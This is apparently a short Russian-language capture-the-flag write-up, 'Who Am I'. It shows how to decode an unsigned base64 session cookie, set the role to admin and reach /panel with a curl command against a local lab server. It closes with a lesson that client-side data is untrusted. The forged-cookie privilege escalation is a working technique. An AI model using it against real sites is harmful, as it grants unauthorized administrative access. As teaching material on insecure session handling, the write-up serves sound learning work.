# Разбор: Who Am I
1. DevTools → Application → Cookies: `session=eyJ1c2VyIjog...` — это base64 (начало `eyJ` = `{"`).
2. Декод: `{"user": "guest", "role": "user"}`. Подписи нет — сервер верит клиенту.
3. Меняем на `"role": "admin"`, кодируем обратно в base64, вставляем в cookie, открываем `/panel`.
4. curl: `curl -b "session=$(echo -n '{"user":"guest","role":"admin"}' | base64 -w0)" http://127.0.0.1:8013/panel`

**Урок:** любые данные на стороне клиента (cookie, localStorage, скрытые поля, JWT без проверки подписи) — первое, что надо проверить в Web.
